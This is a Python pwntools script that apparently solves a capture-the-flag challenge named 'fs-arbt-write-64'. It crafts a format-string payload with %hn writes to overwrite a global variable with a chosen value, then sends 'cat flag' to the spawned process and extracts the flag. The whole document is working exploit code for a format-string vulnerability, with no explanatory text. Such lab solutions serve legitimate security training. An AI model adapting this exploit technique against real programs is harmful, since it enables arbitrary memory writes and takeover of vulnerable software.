from pwn import *
import re

elf = ELF('fs-arbt-write-64')
context.arch = 'amd64'

# target address
addr = elf.symbols['global_random']

# target value for that address
target = 0xfaceb00c

writes = {addr : target}
io = elf.process()

#payload = b"xx" + fmtstr_payload(10, writes, write_size="short", numbwritten=6)

count1 = 0xb00c - 8
count2 = 0xface - 0xb00c

fmt = f"%{count1}c%11$hn%{count2}c%12$hn".encode()
alignment = fmt.ljust(30, b"A")
payload = b"xx" + alignment + p64(addr) + p64(addr + 2)
io.sendlineafter(b"first:", payload)
#io.interactive()
sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
